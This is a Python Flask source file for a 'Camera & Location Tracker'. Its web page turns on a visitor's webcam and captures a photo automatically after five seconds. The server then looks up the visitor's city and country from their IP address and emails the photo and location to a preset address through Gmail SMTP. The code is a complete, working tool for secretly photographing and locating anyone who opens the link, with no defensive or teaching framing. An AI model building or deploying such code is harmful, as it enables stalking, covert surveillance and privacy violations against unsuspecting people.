from flask import Flask, request, render_template_string, jsonify
import requests
import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.image import MIMEImage
import os

app = Flask(__name__)

HTML_PAGE = '''
<!DOCTYPE html>
<html>
<head>
  <title>Camera & Location Tracker</title>
</head>
<body>
  <h2>Camera will auto-capture and send image</h2>
  <video id="video" width="640" height="480" autoplay></video>
  <canvas id="canvas" width="640" height="480" style="display:none;"></canvas>
  <form id="uploadForm" enctype="multipart/form-data">
    <input type="hidden" name="imageData" id="imageData">
  </form>

  <script>
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    const context = canvas.getContext('2d');
    const imageDataInput = document.getElementById('imageData');

    navigator.mediaDevices.getUserMedia({ video: true })
      .then((stream) => {
        video.srcObject = stream;
        setTimeout(() => {
          context.drawImage(video, 0, 0, 640, 480);
          const imageDataURL = canvas.toDataURL("image/jpeg");
          imageDataInput.value = imageDataURL;

          fetch("/upload", {
            method: "POST",
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ imageData: imageDataInput.value })
          })
          .then(response => response.json())
          .then(result => {
            alert(result.message);
          });
        }, 5000); // 5 second delay before auto-capture and send
      })
      .catch((err) => {
        console.error("Error accessing camera: ", err);
      });
  </script>
</body>
</html>
'''

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/upload', methods=['POST'])
def upload():
    data = request.get_json()
    image_data = data['imageData'].split(',')[1]  # Remove data:image/jpeg;base64,
    image_bytes = bytes(image_data, encoding='utf-8')
    import base64
    decoded_image = base64.b64decode(image_bytes)

    image_path = 'captured.jpg'
    with open(image_path, 'wb') as f:
        f.write(decoded_image)

    ip = request.remote_addr
    try:
        loc_data = requests.get(f"http://ip-api.com/json/{ip}").json()
        location = f"{loc_data.get('city')}, {loc_data.get('country')}"
    except:
        location = "Unknown"

    send_email_with_image(image_path, location)

    return jsonify({"message": "Image captured and email sent!"})

def send_email_with_image(image_path, location):
    msg = MIMEMultipart()
    msg['From'] = 'your_email@gmail.com'
    msg['To'] = 'receiver_email@gmail.com'
    msg['Subject'] = f'Image Capture with Location: {location}'

    with open(image_path, 'rb') as img:
        img_data = img.read()
        image = MIMEImage(img_data, name=os.path.basename(image_path))
        msg.attach(image)

    server = smtplib.SMTP('smtp.gmail.com', 587)
    server.starttls()
    server.login('your_email@gmail.com', 'your_app_password')
    server.send_message(msg)
    server.quit()

if __name__ == '__main__':
    app.run(debug=True)
